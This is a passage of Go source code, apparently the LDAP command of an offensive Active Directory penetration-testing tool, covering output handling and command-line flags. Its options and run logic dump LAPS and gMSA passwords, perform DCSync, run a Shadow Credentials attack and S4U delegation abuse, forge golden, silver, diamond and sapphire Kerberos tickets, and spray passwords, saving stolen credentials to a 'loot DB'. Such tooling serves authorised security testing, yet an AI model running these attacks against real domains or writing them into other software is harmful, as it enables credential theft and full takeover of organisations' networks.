					out.TreeEntryColored(fmt.Sprintf("%s (%d member(s))", g.Name, len(g.Members)), core.ColorRed, last)
					for j, m := range g.Members {
						out.TreeDetail("Member", m, j == len(g.Members)-1)
					}
				}
			}
		}

		if ldapEnumLAPS {
			entries, err := ldapcreds.EnumLAPS(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("LAPS Passwords", len(entries))
				for i, e := range entries {
					last := i == len(entries)-1
					ver := fmt.Sprintf("LAPSv%d", e.Version)
					label := fmt.Sprintf("%s [%s]", e.ComputerName, ver)
					out.TreeEntryColored(label, core.ColorRed, last)
					out.TreeDetail("Password", e.Password, false)
					if e.Expiration != "" {
						out.TreeDetail("Expiration", e.Expiration, true)
					}
					db.AddCred(db.Cred{Domain: ldapDomain, Username: e.ComputerName, Secret: e.Password, IsHash: false})
				}
			}
		}

		if ldapEnumACEs {
			aces, err := ldapacl.EnumDangerousACEs(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				// Group by object for readability.
				type objKey struct{ name, typ string }
				grouped := make(map[objKey][]ldapacl.ACEEntry)
				var order []objKey
				for _, a := range aces {
					k := objKey{a.ObjectName, a.ObjectType}
					if _, exists := grouped[k]; !exists {
						order = append(order, k)
					}
					grouped[k] = append(grouped[k], a)
				}
				out.Section("Dangerous ACEs", len(aces))
				for i, k := range order {
					entries := grouped[k]
					lastObj := i == len(order)-1
					label := fmt.Sprintf("%s (%s)", k.name, k.typ)
					out.TreeEntry(label, lastObj)
					for j, a := range entries {
						lastAce := j == len(entries)-1
						color := core.ColorYellow
						if a.Severity == "critical" {
							color = core.ColorRed
						}
						out.TreeDetail(a.Right, fmt.Sprintf("%s%s%s → %s", color, a.TrusteeName, core.ColorReset, a.TrusteeSID), lastAce)
					}
				}
			}
		}

		if ldapEnumGMSA {
			entries, err := ldapcreds.EnumGMSA(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("gMSA Accounts", len(entries))
				for i, e := range entries {
					last := i == len(entries)-1
					color := core.ColorYellow
					if e.NTHash != "" {
						color = core.ColorRed
					}
					out.TreeEntryColored(e.SAMAccountName, color, last)
					for j, r := range e.AllowedReaders {
						isLastReader := j == len(e.AllowedReaders)-1 && e.NTHash == ""
						out.TreeDetail("Allowed reader", r, isLastReader)
					}
					if e.NTHash != "" {
						out.TreeDetail("NT Hash", e.NTHash, true)
						db.AddCred(db.Cred{Domain: ldapDomain, Username: e.SAMAccountName, Secret: e.NTHash, IsHash: true})
					}
				}
			}
		}

		if ldapEnumPSO {
			psos, err := ldappriv.EnumPSO(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Fine-Grained Password Policies (PSO)", len(psos))
				for i, p := range psos {
					last := i == len(psos)-1
					out.TreeEntryColored(fmt.Sprintf("%s (precedence %d)", p.Name, p.Precedence), core.ColorYellow, last)
					out.TreeDetail("Min Length", fmt.Sprintf("%d", p.MinPwdLength), false)
					out.TreeDetail("History", fmt.Sprintf("%d", p.PwdHistoryLength), false)
					out.TreeDetail("Lockout Threshold", fmt.Sprintf("%d", p.LockoutThreshold), false)
					complexity := fmt.Sprintf("%sNo%s", core.ColorRed, core.ColorReset)
					if p.ComplexityEnabled {
						complexity = fmt.Sprintf("%sYes%s", core.ColorGreen, core.ColorReset)
					}
					out.TreeDetail("Complexity", complexity, false)
					if p.ReversibleEncrypt {
						out.TreeDetail("Reversible Encrypt", fmt.Sprintf("%sYes (cleartext exposed!)%s", core.ColorRed, core.ColorReset), false)
					}
					for j, t := range p.AppliesTo {
						out.TreeDetail("Applies to", t, j == len(p.AppliesTo)-1)
					}
				}
			}
		}

		if ldapEnumAdminCount {
			entries, err := ldappriv.EnumAdminCount(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("AdminCount=1 Objects (AdminSDHolder protected)", len(entries))
				for i, e := range entries {
					last := i == len(entries)-1
					label := fmt.Sprintf("%s (%s)", e.SAMAccountName, e.ObjectType)
					color := core.ColorYellow
					if e.ObjectType == "group" {
						color = core.ColorRed
					}
					out.TreeEntryColored(label, color, last)
				}
			}
		}

		if ldapShadowCredsAdd != "" {
			res, err := ldapacl.AddShadowCred(session, ldapShadowCredsAdd, ldapDomain, job.Target)
			if err != nil {
				out.Failure(fmt.Sprintf("[ShadowCreds] %s", core.FriendlyError(err)))
			} else {
				out.Section("Shadow Credentials Attack", 1)
				out.TreeEntryColored(res.SAMAccountName, core.ColorRed, false)
				out.TreeDetail("DN", res.DN, false)
				out.TreeDetail("NT Hash", res.NTHash, true)
			}
		}

		if ldapS4U != "" {
			res, err := ldapkrb.S4U(job.Target, ldapDomain, job.Cred.Username, job.Cred.Password, job.Cred.Hash, ldapAESKey, ldapImpersonate, ldapS4U, forgeOutBase())
			if err != nil {
				out.Failure(fmt.Sprintf("[S4U] %s", core.FriendlyError(err)))
			} else {
				out.Section("S4U2Proxy (constrained delegation)", 1)
				out.TreeEntryColored(fmt.Sprintf("%s -> %s", res.Impersonated, res.TargetSPN), core.ColorRed, false)
				out.TreeDetail("kirbi", res.KirbiPath, res.CCachePath == "")
				if res.CCachePath != "" {
					out.TreeDetail("ccache", res.CCachePath, true)
				}
			}
		}

		if ldapGolden || ldapSilver != "" {
			sid := ldapForgeSID
			if sid == "" {
				if info, err := ldapenum.GetDomainInfo(session, ldapDomain); err == nil {
					sid = info.SID
				}
			}
			user := ldapImpersonate
			if ldapGolden {
				res, err := ldapkrb.ForgeGolden(ldapDomain, sid, user, ldapForgeRID, ldapForgeKey, ldapForgeEType, forgeOutBase())
				if err != nil {
					out.Failure(fmt.Sprintf("[Golden] %s", core.FriendlyError(err)))
				} else {
					out.Section("Golden Ticket", 1)
					out.TreeEntryColored(user, core.ColorRed, false)
					out.TreeDetail("kirbi", res.KirbiPath, res.CCachePath == "")
					if res.CCachePath != "" {
						out.TreeDetail("ccache", res.CCachePath, true)
					}
				}
			}
			if ldapSilver != "" {
				res, err := ldapkrb.ForgeSilver(ldapDomain, sid, user, ldapForgeRID, ldapForgeKey, ldapForgeEType, ldapSilver, forgeOutBase())
				if err != nil {
					out.Failure(fmt.Sprintf("[Silver] %s", core.FriendlyError(err)))
				} else {
					out.Section("Silver Ticket", 1)
					out.TreeEntryColored(fmt.Sprintf("%s @ %s", user, res.SPN), core.ColorRed, false)
					out.TreeDetail("kirbi", res.KirbiPath, res.CCachePath == "")
					if res.CCachePath != "" {
						out.TreeDetail("ccache", res.CCachePath, true)
					}
				}
			}
		}

		if ldapDiamond {
			res, err := ldapkrb.ForgeDiamond(ldapDomain, job.Target, job.Cred.Username, job.Cred.Password, job.Cred.Hash, ldapForgeKey, ldapForgeRID, []uint32{512, 519}, forgeOutBase())
			if err != nil {
				out.Failure(fmt.Sprintf("[Diamond] %s", core.FriendlyError(err)))
			} else {
				out.Section("Diamond Ticket", 1)
				out.TreeEntryColored(job.Cred.Username+" (+Domain/Enterprise Admins)", core.ColorRed, false)
				out.TreeDetail("kirbi", res.KirbiPath, res.CCachePath == "")
				if res.CCachePath != "" {
					out.TreeDetail("ccache", res.CCachePath, true)
				}
			}
		}
		if ldapSapphire {
			res, err := ldapkrb.ForgeSapphire(ldapDomain, job.Target, job.Cred.Username, job.Cred.Password, job.Cred.Hash, ldapForgeKey, ldapImpersonate, ldapForgeEType, forgeOutBase())
			if err != nil {
				out.Failure(fmt.Sprintf("[Sapphire] %s", core.FriendlyError(err)))
			} else {
				out.Section("Sapphire Ticket", 1)
				out.TreeEntryColored(ldapImpersonate, core.ColorRed, false)
				out.TreeDetail("kirbi", res.KirbiPath, res.CCachePath == "")
				if res.CCachePath != "" {
					out.TreeDetail("ccache", res.CCachePath, true)
				}
			}
		}

		if doDCSync {
			secrets, err := ldapcreds.DCSync(job.Target, ldapDomain, job.Cred.Username, job.Cred.Password, job.Cred.Hash, ldapDCSync)
			if err != nil {
				out.Failure(fmt.Sprintf("[DCSync] %s", core.FriendlyError(err)))
			} else {
				out.Section("DCSync Secrets", len(secrets))
				for i, s := range secrets {
					last := i == len(secrets)-1
					out.TreeEntryColored(s.NTLM, core.ColorRed, last && len(s.KerberosKeys) == 0 && s.Cleartext == "")
					for j, k := range s.KerberosKeys {
						lastKey := last && s.Cleartext == "" && j == len(s.KerberosKeys)-1
						out.TreeDetail("Kerberos", k, lastKey)
					}
					if s.Cleartext != "" {
						out.TreeDetail("Cleartext", s.Cleartext, last)
					}
					// Feed the loot DB: NT hash (field 3 of user:rid:lm:nt:::) and any cleartext.
					// Skip the empty-password hash: group/computer objects carry it and it's not a usable credential.
					if parts := strings.Split(s.NTLM, ":"); len(parts) >= 4 && parts[3] != "" && parts[3] != "31d6cfe0d16ae931b73c59d7e0c089c0" {
						db.AddCred(db.Cred{Domain: ldapDomain, Username: s.SAMAccountName, Secret: parts[3], IsHash: true})
					}
					if s.Cleartext != "" {
						db.AddCred(db.Cred{Domain: ldapDomain, Username: s.SAMAccountName, Secret: s.Cleartext, IsHash: false})
					}
				}
			}
		}

		for _, m := range runMods {
			m.run(out, session)
		}

		out.Flush()
	})
}

func init() {
	ldapCmd.Flags().StringVarP(&ldapTarget, "target", "t", "", "Target IP, hostname, CIDR, or file path")
	ldapCmd.Flags().StringVarP(&ldapUsername, "username", "u", "", "Username or file of usernames")
	ldapCmd.Flags().StringVarP(&ldapPassword, "password", "p", "", "Password or file of passwords")
	ldapCmd.Flags().StringVarP(&ldapHash, "hash", "H", "", "NT hash (format: [LM:]NT)")
	ldapCmd.Flags().BoolVar(&ldapFromDB, "from-db", false, "Reuse a stored secret from the loot DB for -u when no -p/-H is given (prefers a hash)")
	ldapCmd.Flags().BoolVar(&ldapTargetsFromDB, "targets-from-db", false, "Add every host already in the loot DB to the target list")
	ldapCmd.Flags().BoolVar(&ldapNoBruteforce, "no-bruteforce", false, "Pair -u and -p files line by line (user[i]:pass[i]) instead of trying every combination")
	ldapCmd.Flags().StringVarP(&ldapDomain, "domain", "d", "", "Domain")
	ldapCmd.Flags().BoolVar(&ldapTLS, "tls", false, "Use LDAPS (TLS, port 636)")
	ldapCmd.Flags().IntVar(&ldapPort, "port", 389, "LDAP port")
	ldapCmd.Flags().BoolVar(&ldapNoBanner, "no-banner", false, "Skip the host banner (name, domain, signing, channel binding) shown on login")
	ldapCmd.Flags().BoolVar(&ldapOneline, "oneline", false, "Render the host banner on a single compact line instead of a tree")
	for _, f := range []string{"target", "username", "password", "hash", "no-bruteforce", "domain", "tls", "port", "no-banner", "oneline"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Connection"})
	}

	ldapCmd.Flags().BoolVarP(&ldapKerberos, "kerberos", "k", false, "Authenticate with Kerberos (GSSAPI); derives a TGT from password/hash/AES key or uses a ccache/kirbi")
	ldapCmd.Flags().StringVar(&ldapAESKey, "aes-key", "", "Kerberos AES128/AES256 key (hex) for authentication (implies -k)")
	ldapCmd.Flags().StringVar(&ldapCCache, "ccache", "", "Path to a Kerberos ccache (FILE) for pass-the-ticket (implies -k; default: $KRB5CCNAME)")
	ldapCmd.Flags().StringVar(&ldapKirbi, "kirbi", "", "Path to a .kirbi (KRB-CRED) for pass-the-ticket (implies -k)")
	ldapCmd.Flags().StringVar(&ldapKeytab, "keytab", "", "Path to a Kerberos keytab for authentication (implies -k)")
	for _, f := range []string{"kerberos", "aes-key", "ccache", "kirbi", "keytab"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Authentication"})
	}

	ldapCmd.Flags().BoolVar(&ldapEnumUsers, "users", false, "Enumerate users")
	ldapCmd.Flags().StringVar(&ldapExportUsers, "export-users", "", "Enumerate users and append their SAMAccountName to this file, one per line (implies --users)")
	ldapCmd.Flags().StringVar(&ldapSprayUsers, "spray-users", "", "Enumerate domain users (needs a valid bind) then password-spray them over LDAP with this password/wordlist")
	ldapCmd.Flags().BoolVarP(&ldapListModules, "list-modules", "L", false, "List available modules and exit")
	ldapCmd.Flags().StringSliceVarP(&ldapRunModules, "module", "M", nil, "Run module(s) by name (comma-separated); see -L")
	ldapCmd.Flags().StringVar(&ldapModGroup, "group", "", "Group name for -M group-mem")
	ldapCmd.Flags().BoolVar(&ldapEnumGroups, "groups", false, "Enumerate groups")
	ldapCmd.Flags().BoolVar(&ldapEnumDCs, "dcs", false, "Enumerate domain controllers")
	ldapCmd.Flags().BoolVar(&ldapEnumAdmins, "admins", false, "Enumerate domain admins")
	ldapCmd.Flags().BoolVar(&ldapEnumComputers, "computers", false, "Enumerate computer accounts with OS info")
	ldapCmd.Flags().BoolVar(&ldapDNSDump, "dns-dump", false, "Dump AD-integrated DNS records (host->IP map) from the DomainDnsZones/ForestDnsZones partitions")
	ldapCmd.Flags().StringVar(&ldapDNSOut, "dns-out", "", "With --dns-dump, write the discovered 'IP hostname' entries (A/AAAA) to this file (hosts-file format)")
	ldapCmd.Flags().BoolVar(&ldapUserDesc, "user-desc", false, "List user accounts with a description set (admins often stash passwords there)")
	ldapCmd.Flags().StringVar(&ldapQuery, "query", "", "Run a raw LDAP filter, e.g. '(objectClass=user)' (pair with --query-attrs)")
	ldapCmd.Flags().StringVar(&ldapQueryAttrs, "query-attrs", "", "Comma-separated attributes to return for --query (default: all)")
	ldapCmd.Flags().BoolVar(&ldapEnumPwdPolicy, "pwd-policy", false, "Get password policy")
	ldapCmd.Flags().BoolVar(&ldapEnumTrusts, "trusts", false, "Enumerate domain trusts")
	ldapCmd.Flags().BoolVar(&ldapEnumGPOs, "gpos", false, "Enumerate Group Policy Objects")
	ldapCmd.Flags().BoolVar(&ldapEnumOUs, "ous", false, "Enumerate Organizational Units")
	for _, f := range []string{"users", "export-users", "spray-users", "groups", "dcs", "admins", "computers", "dns-dump", "user-desc", "query", "pwd-policy", "trusts", "gpos", "ous"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Enumeration"})
	}

	ldapCmd.Flags().BoolVar(&ldapEnumDomainInfo, "domain-info", false, "Get domain info (functional level, SID, PDC, DNS servers, naming contexts)")
	ldapCmd.Flags().BoolVar(&ldapEnumPrivilegedGroups, "privileged-groups", false, "Enumerate privileged groups and their members (Domain Admins, Enterprise Admins, etc.)")
	ldapCmd.Flags().BoolVar(&ldapEnumAdminCount, "admin-count", false, "Find objects with adminCount=1 (AdminSDHolder protected)")
	ldapCmd.Flags().BoolVar(&ldapEnumPSO, "pso", false, "Enumerate Fine-Grained Password Policies (PSO) and their targets")
	ldapCmd.Flags().BoolVar(&ldapEnumMAQ, "maq", false, "Get ms-DS-MachineAccountQuota (machine accounts a user can create - RBCD/noPac)")
	for _, f := range []string{"domain-info", "privileged-groups", "admin-count", "pso", "maq"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Domain"})
	}

	ldapCmd.Flags().BoolVar(&ldapEnumKerberoast, "kerberoastable", false, "Find kerberoastable accounts (SPN-based)")
	ldapCmd.Flags().BoolVar(&ldapEnumASREP, "asreproast", false, "Find AS-REP roastable accounts (pre-auth disabled)")
	ldapCmd.Flags().StringVar(&ldapRoastOut, "roast-out", "", "Append --kerberoastable and --asreproast hashes to this file (hashcat format)")
	ldapCmd.Flags().BoolVar(&ldapPasswordSpray, "password-spray", false, "Test credentials only (no enumeration) - use with -u file and -p password")
	ldapCmd.Flags().BoolVar(&ldapContinueOnSuccess, "continue-on-success", false, "During --password-spray, keep testing a user's remaining passwords after a valid one is found (default: stop per user/host)")
	ldapCmd.Flags().IntVar(&ldapLockoutThreshold, "lockout-threshold", 0, "Domain lockout threshold: during --password-spray, stop at threshold-1 attempts per user/host to avoid locking accounts (0 = disabled)")
	for _, f := range []string{"kerberoastable", "asreproast", "roast-out", "password-spray", "continue-on-success", "lockout-threshold"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Kerberos"})
	}

	ldapCmd.Flags().BoolVar(&ldapEnumUnconstrainedDel, "unconstrained", false, "Find accounts with unconstrained delegation (excludes DCs)")
	ldapCmd.Flags().BoolVar(&ldapEnumConstrainedDel, "constrained", false, "Find accounts with constrained delegation + SPNs")
	ldapCmd.Flags().BoolVar(&ldapEnumRBCD, "rbcd", false, "Find accounts with resource-based constrained delegation configured")
	ldapCmd.Flags().StringVar(&ldapS4U, "s4u", "", "Constrained-delegation abuse: S4U2Self+S4U2Proxy to this target SPN as --impersonate, export ccache/kirbi (uses -u creds/-H/--aes-key)")
	ldapCmd.Flags().StringVar(&ldapImpersonate, "impersonate", "Administrator", "User to impersonate for --s4u and forged tickets")
	for _, f := range []string{"unconstrained", "constrained", "rbcd", "s4u", "impersonate"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Delegation"})
	}

	ldapCmd.Flags().BoolVar(&ldapGolden, "golden", false, "Forge a golden ticket (needs --forge-key = krbtgt key); exports ccache/kirbi")
	ldapCmd.Flags().StringVar(&ldapSilver, "silver", "", "Forge a silver ticket for this SPN (needs --forge-key = service account key); exports ccache/kirbi")
	ldapCmd.Flags().BoolVar(&ldapDiamond, "diamond", false, "Forge a diamond ticket: get a real TGT (-u/-p or -H) then re-stamp its PAC with --forge-key (krbtgt key), adding Domain/Enterprise Admins")
	ldapCmd.Flags().BoolVar(&ldapSapphire, "sapphire", false, "Forge a sapphire ticket: graft --impersonate's real PAC (S4U2Self+U2U) into a TGT signed with --forge-key (krbtgt key)")
	ldapCmd.Flags().StringVar(&ldapForgeKey, "forge-key", "", "Signing key (hex): krbtgt key for --golden, service account key for --silver (NT hash = RC4, or AES128/256)")
	ldapCmd.Flags().StringVar(&ldapForgeSID, "forge-sid", "", "Domain SID for forged tickets (auto-resolved from the domain when omitted)")
	ldapCmd.Flags().Uint32Var(&ldapForgeRID, "forge-rid", 500, "RID of the impersonated account in forged tickets")
	ldapCmd.Flags().IntVar(&ldapForgeEType, "forge-key-etype", 0, "Encryption type of --forge-key (0=auto: 16B->RC4, 32B->AES256; use 17 for AES128)")
	ldapCmd.Flags().StringVar(&ldapOutBase, "out", "", "Base filename for exported tickets (default: the impersonated account name)")
	for _, f := range []string{"golden", "silver", "diamond", "sapphire", "forge-key", "forge-sid", "forge-rid", "forge-key-etype", "out"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Ticket Forging"})
	}

	ldapCmd.Flags().BoolVar(&ldapEnumADCS, "adcs", false, "Enumerate CAs and templates, detect ESC1/ESC2/ESC3/ESC4/ESC9")
	ldapCmd.Flags().SetAnnotation("adcs", "group", []string{"ADCS"})

	ldapCmd.Flags().BoolVar(&ldapEnumShadowCreds, "shadow-creds", false, "Find objects with shadow credentials (msDS-KeyCredentialLink)")
	ldapCmd.Flags().BoolVar(&ldapEnumWeakAccounts, "weak-accounts", false, "Find accounts with dangerous UAC flags (no pwd required, reversible encryption, DES...)")
	ldapCmd.Flags().BoolVar(&ldapEnumLAPS, "laps", false, "Dump LAPS passwords (LAPSv1: ms-Mcs-AdmPwd, LAPSv2: msLAPS-Password)")
	ldapCmd.Flags().BoolVar(&ldapEnumGMSA, "gmsa", false, "Dump gMSA passwords as NT hashes (requires read access to msDS-ManagedPassword)")
	ldapCmd.Flags().BoolVar(&ldapEnumACEs, "find-aces", false, "Find dangerous ACEs (GenericAll, WriteDACL, ForceChangePassword, DCSync...) on domain, groups, adminCount users, computers")
	for _, f := range []string{"shadow-creds", "weak-accounts", "laps", "gmsa", "find-aces"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Credential Attacks"})
	}

	ldapCmd.Flags().StringVar(&ldapDCSync, "dcsync", "", `DCSync secrets via MS-DRSR: "all" (default), "DOMAIN\user", "user@domain", a DN, or a bare username (requires replication rights)`)
	ldapCmd.Flags().Lookup("dcsync").NoOptDefVal = "all"
	ldapCmd.Flags().StringVar(&ldapShadowCredsAdd, "shadow-creds-add", "", "Shadow Credentials attack on a target sAMAccountName: write msDS-KeyCredentialLink, PKINIT, UnPAC-the-hash, then clean up (requires GenericWrite over the target)")
	for _, f := range []string{"dcsync", "shadow-creds-add"} {
		ldapCmd.Flags().SetAnnotation(f, "group", []string{"Credential Attacks"})
	}

	rootCmd.AddCommand(ldapCmd)
}
